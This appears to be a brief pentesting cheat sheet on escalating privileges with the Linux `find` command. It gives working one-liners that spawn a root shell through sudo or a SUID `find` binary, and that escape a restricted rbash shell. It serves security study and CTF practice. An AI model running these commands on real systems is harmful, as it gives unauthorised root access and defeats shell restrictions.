# Privilege Escalation: find

* **How it works:** The `find` command is meant to search for files, but its `-exec` flag lets you run any system command directly on the found items.
* **When to use (Use Case):**
  * **Sudo Use Case:** When `sudo -l` shows `(ALL : ALL) NOPASSWD: /usr/bin/find` (admin allowed `find` to run as root).
  * **SUID Use Case:** When `linpeas.sh` or `find / -perm -4000 2>/dev/null` shows `find` has the SUID bit (`-rwsr-xr-x`) owned by root.
  * **Shell Escape Use Case:** When you are trapped inside a restricted shell (`rbash`) and need to break out into a normal shell.

---

### 1. Sudo Method (Gain Root via `sudo`)
* **Use Case:** You have `sudo` permission on `find` without a password.
```bash
sudo find . -exec /bin/sh \; -quit
```

### 2. SUID Method (Gain Root via SUID Bit)
* **Use Case:** The `find` binary has SUID permission (`4755`) set by root. Note that `-p` is mandatory here so the shell does not drop root privileges.
```bash
./find . -exec /bin/sh -p \; -quit
```

### 3. Restricted Shell Escape (`rbash` Bypass)
* **Use Case:** You are stuck in a limited shell where normal commands are blocked, and you want a clean `/bin/sh` shell as your current user.
```bash
find . -exec /bin/sh \; -quit
```
